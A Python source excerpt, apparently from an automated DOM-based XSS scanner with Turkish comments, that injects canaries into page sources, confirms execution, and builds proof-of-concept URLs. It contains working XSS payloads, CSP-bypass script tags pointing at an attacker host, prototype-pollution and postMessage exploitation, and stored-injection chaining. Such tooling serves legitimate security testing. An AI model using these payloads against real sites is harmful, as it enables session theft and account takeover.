            try:
                page.close()
            except Exception:
                pass
            self._sweep_popups()
        return domtaint.hits_from(plan, domtaint.records(vals, cons), [], errs, target)

    def _observe_struct(self, url):
        found = domtaint.struct_params(url)
        self._struct = found
        hits = []
        for param, (enc, obj) in list(found.items())[:3]:
            paths = domtaint.leaf_paths(obj)
            plan = domtaint.Plan(url, [], common=False)
            vals = {p: plan.canary("j", domtaint.struct_name(param, p)) for p in paths}
            got = self._load_plan(plan, domtaint.struct_url(url, param, enc, obj, vals))
            hits.extend(got)
            done = {h["source"][1] for h in got}
            rest = [p for p in paths if domtaint.struct_name(param, p) not in done]
            if len(paths) < 2:
                continue
            for p in rest[:4]:
                plan = domtaint.Plan(url, [], common=False)
                one = {p: plan.canary("j", domtaint.struct_name(param, p))}
                hits.extend(self._load_plan(plan, domtaint.struct_url(url, param, enc, obj, one)))
        return hits

    def chain_stored(self, d):
        key = d.get("store_key") or []
        if len(key) != 2 or not d.get("verified") or not d.get("precondition"):
            return False
        reader = d.get("url") or ""
        w = _WRITERS.get((urlsplit(reader).netloc, key[0], key[1]))
        old = d.get("confirm_marker")
        if not w or not old or not d.get("verified_payload"):
            return False
        m = new_marker()
        payload = d["verified_payload"].replace(old, m)
        try:
            target = domtaint.inject_url(w["url"], tuple(w["source"]), payload)
        except Exception:
            return False

        def nav(p):
            p.goto(target, wait_until="domcontentloaded")
            p.wait_for_timeout(400)
            p.goto(reader, wait_until="domcontentloaded")
        self._gmark = m
        try:
            fired = self._fired(self._run(nav, wait=self.dom_wait), m)
        finally:
            self._gmark = None
        if not fired:
            d["note"] = ((d.get("note") + "; ") if d.get("note") else "") + \
                ("%s adresi bu degeri adresten yaziyor ama yuk o yoldan calismadi"
                 % w["url"])
            return False
        d.pop("precondition", None)
        d.pop("conditional", None)
        d["severity"] = "high"
        d["how"] = "dom-execution-chain"
        d["chain"] = [target, reader]
        d["poc"] = target
        d["payload"] = payload
        d["verified_payload"] = payload
        d["confirm_marker"] = m
        d["note"] = ("zincir: %s adresi parametre degerini %s icine yaziyor; kurban bu "
                     "adresi actiktan sonra %s sayfasina gelince yuk calisir"
                     % (w["url"], (d.get("sources") or ["depo"])[0], reader))
        return True

    def _observe_name(self, url):
        text = "\n".join(str(v) for v in (getattr(self, "_obs_scripts", None) or {}).values())
        shapes = domtaint.name_shapes(text)
        self._name_shapes = shapes
        hits = []
        for i, sh in enumerate(shapes):
            plan = domtaint.Plan(url, [], common=False)
            c = plan.canary("w", "sekil%d" % i)
            val = json.dumps(domtaint.fill_shape(sh, c))
            hits.extend(self._load_plan(plan, url.split("#")[0],
                                        init="window.name=%s;" % json.dumps(val)))
            if hits:
                break
        return hits

    def _observe_keep(self, url):
        text = "\n".join(str(v) for v in (getattr(self, "_obs_scripts", None) or {}).values())
        if not domtaint.KEEP_HINT_RE.search(text):
            return []
        host = urlsplit(url).netloc
        if not host or not urlsplit(url).query:
            return []
        tail = "//" + host
        hits = self._observe(url, [], common=False, suffix=tail)[2]
        for h in hits:
            if h["source"][0] == "q":
                h["keep"] = tail
        return [h for h in hits if h.get("keep")]

    def _observe_hashpre(self, url):
        text = "\n".join(str(v)[:200000]
                         for v in (getattr(self, "_obs_scripts", None) or {}).values())
        hits = []
        for pre in domtaint.hash_prefixes(text):
            plan = domtaint.Plan(url, [], common=False)
            c = plan.canary("h", "#" + pre)
            target = domtaint.inject_url(url, ("h", "#" + pre), c)
            hits.extend(self._load_plan(plan, target, hashfire=True))
        return hits

    def _observe_pp(self, url):
        info = getattr(self, "_store_info", None) or {}
        text = "\n".join([info.get("text") or ""]
                         + list((getattr(self, "_obs_scripts", None) or {}).values()))
        if not domtaint.PP_HINT_RE.search(text):
            return []
        props = domtaint.json_props(text, limit=domtaint.PP_PROPS)
        if not props:
            return []
        shape = re.sub(r"\"[^\"\n]*\"|'[^'\n]*'|\d+", "", text[:60000])
        sig = (urlsplit(url).hostname or "", hash(shape))
        seen = self._pp_seen
        seen[sig] = seen.get(sig, 0) + 1
        if seen[sig] > STORE_SAME_MAX:
            return []
        plan = domtaint.Plan(url, [], common=False)
        vals = {p: plan.canary("o", p) for p in props}
        return self._load_plan(plan, domtaint.pp_url(url, vals))

    def _fetch_shape(self, page_url, source, m):
        value = "<img src=x onerror=alert(/%s/.source)>" % m
        orig = None
        try:
            if source[0] == "q":
                cur = dict(parse_qsl(urlsplit(page_url).query, keep_blank_values=True))
                ref = urljoin(page_url, cur.get(str(source[1])) or "")
                if cur.get(str(source[1])) and urlsplit(ref).netloc == urlsplit(page_url).netloc:
                    r = self.ctx.request.get(ref, headers=dict(self.auth_headers),
                                             timeout=int(self.timeout * 1000),
                                             fail_on_status_code=False)
                    orig = json.loads(r.text())
        except Exception:
            orig = None
        scripts = getattr(self, "_obs_scripts", None) or {}
        props = domtaint.json_props("\n".join(str(v)[:200000] for v in scripts.values()))
        return domtaint.fetch_json(orig, props, value)

    def _exploit_nav(self, url, source, payload):
        kind, name = source
        w = self.dom_wait
        if kind == "j":
            param, path = domtaint.struct_split(name)
            enc, obj = (getattr(self, "_struct", None) or {}).get(param) or (None, None)
            if enc is None:
                return []
            target = domtaint.struct_url(url, param, enc, obj, {path: payload})
            return self._run(lambda p: p.goto(target, wait_until="domcontentloaded"), wait=w)
        if kind == "o":
            target = domtaint.pp_url(url, {name: payload})
            return self._run(lambda p: p.goto(target, wait_until="domcontentloaded"), wait=w)
        if kind in ("q", "f", "h", "k", "p", "s"):
            target = domtaint.inject_url(url, source, payload)
            return self._run(lambda p: p.goto(target, wait_until="domcontentloaded"),
                             hashnav=(kind in ("h", "k")), wait=w)
        if kind == "w":
            sm = re.match(r"sekil(\d+)$", str(name))
            shapes = getattr(self, "_name_shapes", None) or []
            if sm and int(sm.group(1)) < len(shapes):
                payload = json.dumps(domtaint.fill_shape(shapes[int(sm.group(1))], payload))
            return self._dom_inject(url, "name", payload)
        if kind in ("l", "e", "c"):
            tpl = (getattr(self, "_store_shapes", None) or {}).get((kind, name))
            script = domtaint.store_script({kind: {name: domtaint.store_value(tpl, payload)}})

            def nav(p):
                p.add_init_script(script)
                p.goto(url, wait_until="domcontentloaded")
            return self._run(nav, wait=w)
        if kind == "m":
            og = _msg_origin(url, name)
            obj = name.startswith("object")
            sm = re.match(r"sekil(j?)(\d+)\|", name)
            shapes = getattr(self, "_shapes", None) or []

            def nav(p):
                p.goto(url, wait_until="domcontentloaded")
                p.wait_for_timeout(250)
                if sm and int(sm.group(2)) < len(shapes):
                    val = domtaint.fill_shape(shapes[int(sm.group(2))], payload)
                    self._read_only = True
                    try:
                        p.evaluate(domtaint.MSG_RAW_JS,
                                   [[json.dumps(val) if sm.group(1) else val, og]])
                        p.wait_for_timeout(300)
                    finally:
                        self._read_only = False
                    return
                p.evaluate(domtaint.MSG_JS, [[None if obj else payload,
                                              payload if obj else None, og]])
            return self._run(nav, wait=w)
        if kind == "r":
            target = url.split("#")[0]
            att = domtaint.ATTACKER + "/?" + domtaint.frag_quote(payload).replace("'", "%27")
            if str(name).startswith("referrer:"):
                att = domtaint.ATTACKER + "/?" + quote(str(name)[9:], safe="") + "=" + \
                    quote(payload, safe="")

            def nav(p):
                p.route(domtaint.ATTACKER + "/**", lambda rt: rt.fulfill(
                    status=200, content_type="text/html",
                    body=domtaint.attacker_page(target)))
                p.goto(att)
                p.wait_for_url(lambda u: not u.startswith(domtaint.ATTACKER),
                               wait_until="domcontentloaded")
            return self._run(nav, wait=w)
        return []

    def _escape_probe(self, page_url, names, common, hints=None):
        try:
            plan, target, hits, fw = self._observe(page_url, names, common=common,
                                                   suffix=_ESC_SUFFIX, hints=hints)
        except Exception:
            return {}
        out = {}
        for h in hits:
            sn = h.get("snippet") or ""
            c = h.get("canary") or ""
            i = sn.find(c)
            if i < 0:
                continue
            after = sn[i + len(c):i + len(c) + len(_ESC_SUFFIX) + 12]
            pre = sn[:i]
            in_tag = pre.rfind("<") > pre.rfind(">")
            raw = after.startswith("<") or (in_tag and ("'" in after[:8] or '"' in after[:8])) \
                or bool(h.get("aq") and h["aq"] in after[:8])
            k = (h["sink"], h["source"])
            out[k] = "raw" if raw else out.get(k, "esc")
        return out

    def taint_page(self, page_url, names=None, max_hits=8, static_path=False,
                   static_ref=False, origin_hints=None) -> list[dict]:
        common = True
        hints = origin_hints or []
        plan, target, hits, framework = self._observe(page_url, names, hints=hints)
        if self._obs_status >= 400:
            common = False
            plan, target, hits, framework = self._observe(page_url, names, common=False,
                                                          hints=hints)
        ref_rt = self._obs_ref
        extra = list(getattr(self, "_new_names", []) or [])
        if extra:
            names = list(extra) + [n for n in (names or []) if n not in extra]
            plan2, target2, hits2, fw2 = self._observe(page_url, names, common=common,
                                                       hints=hints)
            seen_k = {(h["sink"], h["source"]) for h in hits}
            hits = hits + [h for h in hits2 if (h["sink"], h["source"]) not in seen_k]
            framework = framework or fw2
            ref_rt = ref_rt or self._obs_ref
        if static_path or static_ref or ref_rt:
            try:
                sec = self._observe_secondary(page_url, static_path, static_ref or ref_rt,
                                              names)
            except Exception:
                sec = []
            seen_k = {(h["sink"], h["source"]) for h in hits}
            hits = hits + [h for h in sec if (h["sink"], h["source"]) not in seen_k]
        try:
            skeys = self._store_plan(page_url)
            st_hits = self._observe_stored(page_url, skeys) if skeys else []
        except Exception:
            st_hits = []
        if st_hits:
            seen_k = {(h["sink"], h["source"]) for h in hits}
            hits = hits + [h for h in st_hits if (h["sink"], h["source"]) not in seen_k]
        for extra_fn in (self._observe_struct, self._observe_pp, self._observe_keep,
                         self._observe_name, self._observe_hashpre):
            try:
                more_hits = extra_fn(page_url)
            except Exception as e:
                if _lost_error(e):
                    raise
                more_hits = []
            if more_hits:
                seen_k = {(h["sink"], h["source"]) for h in hits}
                hits = hits + [h for h in more_hits if (h["sink"], h["source"]) not in seen_k]
        try:
            hits = hits + self._import_hits(page_url, names, hits)
        except Exception:
            pass
        html_hits = [h for h in hits if domtaint.sink_class(h["sink"]) == "html"
                     and h["source"][0] not in ("p", "r", "l", "e", "c")]
        esc = {}
        if len(html_hits) >= 2:
            esc = self._escape_probe(page_url, names, common, hints)

        def rank(h):
            if h.get("whole"):
                return -1
            cls = domtaint.sink_class(h["sink"])
            st = esc.get((h["sink"], h["source"]))
            if cls == "html":
                return 0 if st == "raw" else (2 if st is None else 9)
            return 1
        hits = sorted(hits, key=rank)
        out = []
        tried = set()
        done_sinks = set()
        skipped = 0
        n_exp = 0
        n_shape = 0
        trace = {"durum": self._obs_status, "akis": len(hits), "yeni_ad": len(extra),
                 "framework": bool(framework), "akislar": []}
        self._last_trace = trace
        for h in hits:
            src = h["source"]
            th = {"kaynak": _src_label(src), "sink": h["sink"],
                  "kacis": esc.get((h["sink"], src)), "faz": h.get("phase"),
                  "kesit": (h.get("snippet") or "")[:160]}
            if len(trace["akislar"]) < 30:
                trace["akislar"].append(th)
            if rank(h) >= 9:
                skipped += 1
                th["sonuc"] = "kacisli-atlandi"
                continue
            if h["sink"] in done_sinks:
                th["sonuc"] = "sink-zaten-dogrulandi"
                continue
            if domtaint.parse_error(h["sink"], h.get("snippet")):
                th["sonuc"] = "ayristirma-hatasi"
                continue
            shaped = src[0] == "m" and str(src[1]).startswith("sekil")
            key = (domtaint.sink_class(h["sink"]), domtaint.payload_family(h["sink"]), src)
            if domtaint.selector_error(h["sink"], h.get("snippet")):
                key = ("selector", src[0])
            elif shaped:
                key = ("sekil", h["sink"])
            if key in tried:
                th["sonuc"] = "ayni-sinif-kaynak-denendi"
                continue
            if (n_shape >= MSG_SHAPE_HITS) if shaped else (n_exp >= max_hits):
                skipped += 1
                th["sonuc"] = "sinir-asildi"
                if not h.get("spec"):
                    out.append({"url": page_url, "how": "dom-runtime-taint",
                                "sources": [_src_label(src)], "sinks": [h["sink"]],
                                "snippet": h.get("snippet", "")[:200], "verified": False,
                                "severity": "medium", "params": list(names or [])[:60],
                                "untried": True,
                                "note": "akis goruldu ama sayfa basina deneme siniri doldugu "
                                        "icin yuk denenmedi; elle bakilmali"})
                continue
            th["sonuc"] = "tetiklenmedi"
            tried.add(key)
            if shaped:
                n_shape += 1
            else:
                n_exp += 1
            m = new_marker()
            lead = {"url": page_url, "how": "dom-runtime-taint", "sources": [_src_label(src)],
                    "sinks": [h["sink"]], "snippet": h.get("snippet", "")[:200],
                    "verified": False, "severity": "medium", "params": list(names or [])[:60]}
            if h.get("phase") == "interaction":
                lead["trigger"] = "interaction"
            pls = domtaint.exploit_payloads(h["sink"], h.get("snippet", ""),
                                            h.get("canary", ""), m, aq=h.get("aq"))
            if h.get("trav") and h["sink"] in domtaint.FETCH_SINKS:
                pls = _trav_fetch_payloads(page_url, h["trav"], m)
                lead["note"] = ("istek adresi sabit bir yolun ardina ekleniyor (%s); ../ ile "
                                "ayni kokte parametresini JSON yanitina yazan uca gidilir ve "
                                "yanit sayfaya HTML olarak yazilir" % h["trav"][-60:])
            elif h.get("trav"):
                pls = _trav_payloads(page_url, h["trav"], m)
                lead["note"] = ("betik adresi sabit bir yolun ardina ekleniyor (%s); ../ ile "
                                "ayni kokte parametresini betik icine yazan uca gidilir"
                                % h["trav"][-60:])
            if src[0] == "p":
                pls = [x.replace("alert(/%s/.source)" % m, "alert('%s')" % m) for x in pls]
            if h.get("keep"):
                pls = [x + h["keep"] for x in pls]
                lead["note"] = ("sayfa degerde kendi konak adini ariyor; yukun sonuna %s "
                                "eklenince denetim geciliyor" % h["keep"])
            elif src[0] in ("q", "f", "h", "k"):
                pls = pls + [quote(x, safe="") for x in pls[:3]]
            shaped_from = len(pls)
            if h["sink"] in domtaint.FETCH_SINKS and not h.get("trav"):
                pls = pls + pls[:FETCH_SHAPE_MAX]
            for pi, payload in enumerate(pls):
                if pi == shaped_from:
                    self._atk_bodies[m] = ("application/json",
                                           self._fetch_shape(page_url, src, m))
                if self._fired(self._exploit_nav(page_url, src, payload), m):
                    phase = self._phase_of(m)
                    lead["verified"] = True
                    lead["how"] = "dom-execution"
                    lead["severity"] = "high"
                    lead["verified_payload"] = payload
                    lead["payload"] = payload
                    lead["verified_via"] = src[0]
                    lead["confirm_marker"] = m
                    lead["trigger"] = phase
                    lead["poc"] = (domtaint.inject_url(page_url, src, payload)
                                   if src[0] in ("q", "f", "h", "k", "p", "s") else page_url)
                    notes = []
                    if m in self._atk_bodies:
                        notes.append("sayfa yaniti JSON olarak okuyup alanlarini HTML olarak "
                                     "yaziyor; saldirgan kokeni ayni bicimde JSON doner")
                    if src[0] == "o":
                        lead["poc"] = domtaint.pp_url(page_url, {src[1]: payload})
                        notes.append("prototip kirliligi: Object.prototype.%s adresle "
                                     "yazilabiliyor ve sinke ulasiyor" % src[1])
                    if src[0] == "j":
                        sp, spath = domtaint.struct_split(src[1])
                        senc, sobj = (getattr(self, "_struct", None) or {}).get(sp) or ("json", {})
                        lead["poc"] = domtaint.struct_url(page_url, sp, senc, sobj, {spath: payload})
                        notes.append("yapili parametre: %s degeri %s olarak cozulur, yuk %s "
                                     "alanina yazildi" % (
                                         sp, "JSON" if senc == "json" else "base64 JSON",
                                         _struct_label(src[1])))
                    if phase != "auto":
                        notes.append("kullanici etkilesimi gerekir (sayfadaki gorunur "
                                     "bir elemana tiklama)")
                    if src[0] == "m":
                        og = _msg_origin(page_url, src[1])
                        sm = re.match(r"sekil(j?)(\d+)\|", str(src[1]))
                        shp = getattr(self, "_shapes", None) or []
                        if sm and int(sm.group(2)) < len(shp):
                            notes.append("mesaj bicimi%s: %s" % (
                                " (JSON metni olarak)" if sm.group(1) else "",
                                json.dumps(domtaint.fill_shape(shp[int(sm.group(2))],
                                                               "PAYLOAD"))[:400]))
                        notes.append("postMessage kaynakli: saldirgan sayfanin bu sayfayi "
                                     "cerceveleyebilmesi ya da window.open ile acabilmesi "
                                     "gerekir; kabul edilen origin: %s" % og)
                    elif src[0] == "w":
                        sm = re.match(r"sekil(\d+)$", str(src[1]))
                        shp = getattr(self, "_name_shapes", None) or []
                        if sm and int(sm.group(1)) < len(shp):
                            notes.append("window.name JSON olarak cozuluyor; bicim: %s" % (
                                json.dumps(domtaint.fill_shape(shp[int(sm.group(1))],
                                                               "PAYLOAD"))[:400]))
                        notes.append("window.name kaynakli: saldirgan sayfa hedefi isimli "
                                     "pencerede acar")
                    elif src[0] in ("l", "e", "c"):
                        lead["severity"] = "medium"
                        lead["precondition"] = "stored-source"
                        lead["conditional"] = True
                        lead["store_key"] = [src[0], str(src[1])]
                        notes.append("%s kaynakli: tek basina URL ile tetiklenmez; saldirganin "
                                     "bu degeri yazabilmesi gerekir (ayni origin'de baska bir "
                                     "enjeksiyon, alt alan adindan cerez yazma ya da degeri "
                                     "URL'den dolduran baska bir sayfa)" % _src_label(src))
                    elif src[0] == "r":
                        rn = str(src[1])[9:] if str(src[1]).startswith("referrer:") else ""
                        notes.append("document.referrer kaynakli: saldirgan sayfa "
                                     "<meta name=referrer content=unsafe-url> ile "
                                     "%s/?%s<payload> adresinden hedefe yonlendirir"
                                     % (domtaint.ATTACKER, (rn + "=") if rn else ""))
                    elif src[0] == "p":
                        notes.append("yol kaynakli: payload URL yolunun son parcasina eklenir")
                    if notes:
                        lead["note"] = "; ".join(notes)
                    done_sinks.add(h["sink"])
                    th["sonuc"] = "dogrulandi"
                    th["faz"] = phase
                    break
            if h.get("spec") and not lead.get("verified"):
                continue
            out.append(lead)
        self._taint_skipped = skipped
        trace["atlanan"] = skipped
        scripts = getattr(self, "_obs_scripts", None) or {}
        doc_text = scripts.get("\x00belge") or ""
        wraps = domtaint.template_wraps(
            doc_text, "\n".join(str(v)[:200000] for k, v in scripts.items()
                                if k != "\x00belge"))
        if framework or wraps:
            c = self.csti_page(page_url, names, wraps)
            if c is not None:
                out.append(c)
        return out

    def _csti_probe(self, page_url, names, wrap):
        plan = domtaint.Plan(page_url, names)
        values = {}

        def vf(kind, name):
            c = plan.canary(kind, name)
            values[c] = (kind, name)
            return ("'%s'+7*191" % c) if wrap is None else (c + wrap[0] + "7*191" + wrap[1])

        target = plan.build(vf)
        page = self._new_page()
        text = ""
        syms = None
        try:
            page.on("dialog", lambda d: _safe_dismiss(d))
            page.goto(target, wait_until="domcontentloaded")
            self._settle(page, self.dom_wait)
            text = page.evaluate("document.body ? document.body.innerText : ''") or ""
            syms = page.evaluate(_NG_SYMBOLS_JS)
        except Exception:
            pass
        finally:
            try:
                page.close()
            except Exception:
                pass
        if not (isinstance(syms, list) and len(syms) == 2 and all(
                isinstance(x, str) and 0 < len(x) <= 6 for x in syms)):
            syms = None
        for c, s in values.items():
            if c + "1337" in text:
                return s, syms
        return None, syms

    def csti_page(self, page_url, names=None, wraps=None):
        wrap = ("{{", "}}")
        src, syms = self._csti_probe(page_url, names, wrap)
        if src is None and syms and tuple(syms) != wrap:
            wrap = tuple(syms)
            src, _ = self._csti_probe(page_url, names, wrap)
        for w in (wraps or ()):
            if src is not None:
                break
            if tuple(w) == ("{{", "}}"):
                continue
            wrap = tuple(w)
            src, _ = self._csti_probe(page_url, names, wrap)
        if src is None:
            wrap = None
            src, _ = self._csti_probe(page_url, names, None)
        if src is None:
            return None
        m = new_marker()
        lead = {"url": page_url, "how": "csti-client", "sources": [_src_label(src)],
                "sinks": ["template-expression"], "verified": False, "severity": "medium",
                "evaluated": True}
        for payload in domtaint.csti_payloads(m, wrap is None, wrap or ("{{", "}}")):
            if self._fired(self._exploit_nav(page_url, src, payload), m):
                lead.update({"verified": True, "how": "dom-execution", "severity": "high",
                             "verified_payload": payload, "payload": payload,
                             "verified_via": src[0], "confirm_marker": m,
                             "poc": domtaint.inject_url(page_url, src, payload)})
                break
        return lead

    def confirm_dom(self, d) -> bool:
        kinds = _dom_kinds(d.get("sources", []))
        base = (d.get("url") or "").split("#")[0]
        if not kinds or not base:
            d["verified"] = False
            return False
        sinks = d.get("sinks", [])
        js_sink = any(s in _JS_SINKS for s in sinks)
        url_sink = any(any(u in (s or "") for u in _URL_SINKS) for s in sinks)
        m = new_marker()
        names = d.get("params") or []
        lite = bool(d.pop("_lite", False))
        for kind in kinds[:LITE_KINDS] if lite else kinds:
            cands = _dom_candidates(js_sink, m, url_sink)
            if lite:
                cands = _lite_candidates(m)
            for payload in cands:
                self._last_target = None
                if self._fired(self._dom_inject(base, kind, payload, names), m):
                    phase = self._phase_of(m)
                    d["verified"] = True
                    d["how"] = "dom-execution"
                    d["severity"] = "high"
                    d["verified_payload"] = payload
                    d["verified_via"] = kind
                    d["payload"] = payload
                    d["trigger"] = phase
                    d["confirm_marker"] = m
                    if kind == "hash":
                        d["poc"] = base + "#" + payload
                    elif kind == "search":
                        d["poc"] = self._minimize_search(base, payload, names, m) \
                            or self._last_target or base
                    else:
                        d["poc"] = base
                        d["note"] = "kaynak %s: PoC icin degeri %s uzerinden ver" % (
                            kind, {"name": "window.name", "message": "postMessage",
                                   "cookie": "cerez", "storage": "localStorage"}.get(kind, kind))
                        if kind in ("cookie", "storage"):
                            d["severity"] = "medium"
                            d["precondition"] = "stored-source"
                            d["conditional"] = True
                    if phase != "auto":
                        d["note"] = ((d.get("note") + "; ") if d.get("note") else "") + \
                            "kullanici etkilesimi gerekir"
                    return True
        if url_sink and "search" in kinds:
            for target, pname in _keep_targets(base, m)[:KEEP_PARAMS]:
                got = self._run(lambda p, _t=target: p.goto(_t, wait_until="domcontentloaded"),
                                wait=self.dom_wait)
                if self._fired(got, m):
                    phase = self._phase_of(m)
                    d["verified"] = True
                    d["how"] = "dom-execution"
                    d["severity"] = "high"
                    d["verified_payload"] = "javascript:alert(/%s/.source)//" % m
                    d["payload"] = d["verified_payload"]
                    d["verified_via"] = "search"
                    d["trigger"] = phase
                    d["confirm_marker"] = m
                    d["poc"] = target
                    d["note"] = ("yonlendirme: %s parametresinin ozgun degeri yukun sonunda "
                                 "korununca sayfanin deger denetimi geciliyor" % pname)
                    if phase != "auto":
                        d["note"] += "; kullanici etkilesimi gerekir"
                    return True
        d["verified"] = False
        if lite:
            d["note"] = LITE_NOTE
        return False

    def _minimize_search(self, base, payload, names, m):
        parts = urlsplit(base)
        try:
            existing = [k for k, _ in parse_qsl(parts.query, keep_blank_values=True)]
        except Exception:
            existing = []
        cands = []
        for n in list(names or []) + existing + list(domtaint.COMMON_NAMES):
            if n and n not in cands:
                cands.append(n)
        for n in cands[:6]:
            url = domtaint.inject_url(base, ("q", n), payload)
            if self._fired(self._run(lambda p, u=url: p.goto(u, wait_until="domcontentloaded"),
                                     wait=self.dom_wait), m):
                return url
        return None


_ESC_SUFFIX = "<x'\""


def _msg_origin(url, name):
    if "|" in str(name):
        return str(name).split("|", 1)[1]
    return domtaint.msg_origins(url)[0]


def _safe_dismiss(d):
    try:
        d.dismiss()
    except Exception:
        pass


CSP_NONCE_RE = re.compile(r"'nonce-([A-Za-z0-9+/_=\-]+)'")
CALLBACK_NAMES = ("callback", "jsonp", "cb", "jsoncallback", "jsonpcallback", "call", "func",
                  "function", "handler", "oncomplete")
_GADGETS = {}
GADGET_MAX = 4


def _csp_directives(csp):
    out = {}
    for part in (csp or "").split(";"):
        bits = part.strip().split()
        if bits:
            out.setdefault(bits[0].lower(), [x for x in bits[1:]])
    return out


def note_gadgets(findings):
    _GADGETS.clear()
    for f in findings or []:
        try:
            parts = urlsplit(f.get("url") or "")
        except ValueError:
            continue
        name = f.get("param") or ""
        ct = (f.get("content_type") or "").lower()
        if (f.get("method") or "GET").upper() != "GET" or not name or not parts.hostname:
            continue
        if "javascript" not in ct and name.lower() not in CALLBACK_NAMES:
            continue
        lst = _GADGETS.setdefault(parts.netloc.lower(), [])
        item = (parts.path or "/", name)
        if item not in lst and len(lst) < 12:
            lst.append(item)


_WRITERS = {}
HEADER_SECOND_MAX = 3
CACHE_BUST = "xpcb"
GADGET_SCRIPTS = 6
_SCRIPT_SRC_RE = re.compile(r"<script\b[^>]*?\bsrc\s*=\s*[\"']?([^\"'\s>]+)", re.IGNORECASE)


def _attr_gadget_payloads(names, m):
    if not names:
        return []
    call = "alert(/%s/.source)" % m
    values = ("data:text/javascript,%s" % call,
              "https://%s/%s.js" % (domtaint.ATTACKER_HOST, m),
              call,
              "<img src=x onerror=%s>" % call,
              "javascript:%s" % call)
    out = []
    for v in values:
        attrs = " ".join('data-%s="%s"' % (n, v) for n in names)
        body = "<div %s>x</div>" % attrs
        out.append(body)
        out.append('">' + body)
    return out


QUIET_HANDLER_RE = re.compile(
    r"\bon(?:toggle|beforetoggle|animationstart|animationend|transitionend|"
    r"contentvisibilityautostatechange|scrollend|pointerrawupdate|auxclick)\s*=", re.IGNORECASE)
QUIET_MAX = 14


def _quiet_candidates(contexts, m):
    out = []
    for c in list(contexts or []) + ["html", "attribute"]:
        if not c or c == "none":
            continue
        for p in _payloads_for(c, m):
            if QUIET_HANDLER_RE.search(p) and p not in out:
                out.append(p)
    out.sort(key=len)
    return out[:QUIET_MAX]


XHTML_NS = "http://www.w3.org/1999/xhtml"


def _xml_candidates(m):
    call = "alert(/%s/.source)" % m
    core = ('<x:script xmlns:x="%s">%s</x:script>' % (XHTML_NS, call),
            '<x:img xmlns:x="%s" src="x" onerror="%s"/>' % (XHTML_NS, call),
            '<svg xmlns="http://www.w3.org/2000/svg" onload="%s"/>' % call)
    out = list(core)
    out.append("]]>" + core[0] + "<![CDATA[")
    out.append("-->" + core[0] + "<!--")
    for q in ('"', "'"):
        out.append('%s><x:script xmlns:x="%s">%s</x:script><x:i xmlns:x="%s" a=%s'
                   % (q, XHTML_NS, call, XHTML_NS, q))
    return out


FETCH_SHAPE_MAX = 4


def _trav_fetch_payloads(page_url, pre, m):
    try:
        host = urlsplit(page_url).netloc.lower()
    except ValueError:
        return []
    value = quote("<img src=x onerror=alert(/%s/.source)>" % m, safe="")
    up = "../" * max(0, pre.count("/") - (1 if pre.startswith("/") else 0))
    return ["%s%s?%s=%s" % (up, path.lstrip("/"), quote(name, safe=""), value)
            for path, name in transport.json_gadgets(host)[:GADGET_MAX]]


def _trav_payloads(page_url, pre, m):
    try:
        host = urlsplit(page_url).netloc.lower()
    except ValueError:
        return []
    call = "alert(/%s/.source)" % m
    up = "../" * max(0, pre.count("/") - (1 if pre.startswith("/") else 0))
    out = []
    for path, name, forms in transport.js_gadgets(host)[:GADGET_MAX]:
        for form in forms[:3]:
            out.append("%s%s?%s=%s" % (up, path.lstrip("/"), quote(name, safe=""),
                                       form.replace("CALL", call)))
    return out


def _csp_candidates(seen, f, m):
    d = _csp_directives(seen[-1])
    src = d.get("script-src-elem") or d.get("script-src") or d.get("default-src")
    if src is None:
        return []
    low = [x.lower() for x in src]
    call = "alert(/%s/.source)" % m
    out = []

    def add(payload, why):
        for pre in ("", '">', "'>", "</script>"):
            out.append((pre + payload, why))

    nonces = [CSP_NONCE_RE.findall(c) for c in seen]
    first = nonces[0][0] if nonces and nonces[0] else None
    if first and len(seen) >= 2 and all(n and n[0] == first for n in nonces):
        add('<script nonce="%s">%s</script>' % (first, call),
            "nonce her yanitta ayni (%s)" % first[:24])
    if "base-uri" not in d and (first or "'strict-dynamic'" in low):
        add('<base href="https://%s/%s/">' % (domtaint.ATTACKER_HOST, m),
            "base-uri yok; goreli betik adresleri saldirgan kokune cekilir")
    if any(x in ("*", "https:", "http:") for x in low):
        add('<script src="https://%s/%s.js"></script>' % (domtaint.ATTACKER_HOST, m),
            "script-src her kokene izin veriyor")
    if "data:" in low:
        add('<script src="data:text/javascript,%s"></script>' % call,
            "script-src data: semasina izin veriyor")
    try:
        host = urlsplit(f.get("url") or "").netloc.lower()
    except ValueError:
        host = ""
    if "'self'" in low or any(host and host in x for x in low):
        for path, name in (_GADGETS.get(host) or [])[:GADGET_MAX]:
            add('<script src="%s?%s=%s//"></script>' % (path, quote(name, safe=""), call),
                "ayni kokte betik donduren uc: %s?%s=" % (path, name))
        for path, name, forms in transport.js_gadgets(host)[:GADGET_MAX]:
            for form in forms[:3]:
                add('<script src="%s?%s=%s"></script>' % (
                    path, quote(name, safe=""), form.replace("CALL", call)),
                    "ayni kokte parametresini betik icine yazan uc: %s?%s=" % (path, name))
    if "'unsafe-inline'" in low and not first and "'strict-dynamic'" not in low:
        return out
    return out


def _struct_label(name):
    try:
        param, path = domtaint.struct_split(str(name))
        return param + "".join("[%s]" % x if isinstance(x, int) else "." + str(x) for x in path)
    except Exception:
        return str(name)


def _src_label(src):
    kind, name = src
    return {"q": "query:" + str(name), "f": "fragment-route:" + str(name),
            "h": "location.hash", "k": "location.hash:" + str(name),
            "s": "location.search",
            "w": "window.name", "p": "location.pathname",
            "r": "document.referrer" + ((":" + str(name)[9:])
                                        if str(name).startswith("referrer:") else ""),
            "l": "localStorage:%s" % name, "e": "sessionStorage:%s" % name,
            "c": "cerez:%s" % name,
            "j": "query:%s" % _struct_label(name),
            "o": "prototip:__proto__[%s]" % name,
            "m": "postMessage:" + str(name).split("|")[0]}.get(kind, str(src))


BROWSER_LOCALE = "en-US"
VERIFY_METHODS = ("GET", "CSTI-GET", "PATH", "POST", "POST-JSON", "GRAPHQL",
                  "HEADER", "COOKIE", "STORED")


_TAINT_COVERED = ("search", "hash", "name", "message", "path", "referrer")
_TAINT_STORED = ("storage", "cookie")


PAGE_ASSET_EXT = frozenset((
    "js", "mjs", "cjs", "css", "json", "xml", "rss", "atom", "wasm", "map", "txt", "csv",
    "xls", "xlsx", "doc", "docx", "ppt", "pptx", "pdf", "zip", "rar", "gz", "png", "jpg",
    "jpeg", "gif", "svg", "ico", "bmp", "webp", "woff", "woff2", "ttf", "otf", "eot", "mp3",
    "mp4", "webm", "avi", "mov", "m4s", "jsdbx"))
ASSET_PAGES = 3


def _page_asset(path):
    last = (path or "").rsplit("/", 1)[-1]
    return "." in last and last.rsplit(".", 1)[-1].lower() in PAGE_ASSET_EXT


def _pick_pages(pages, per_host):
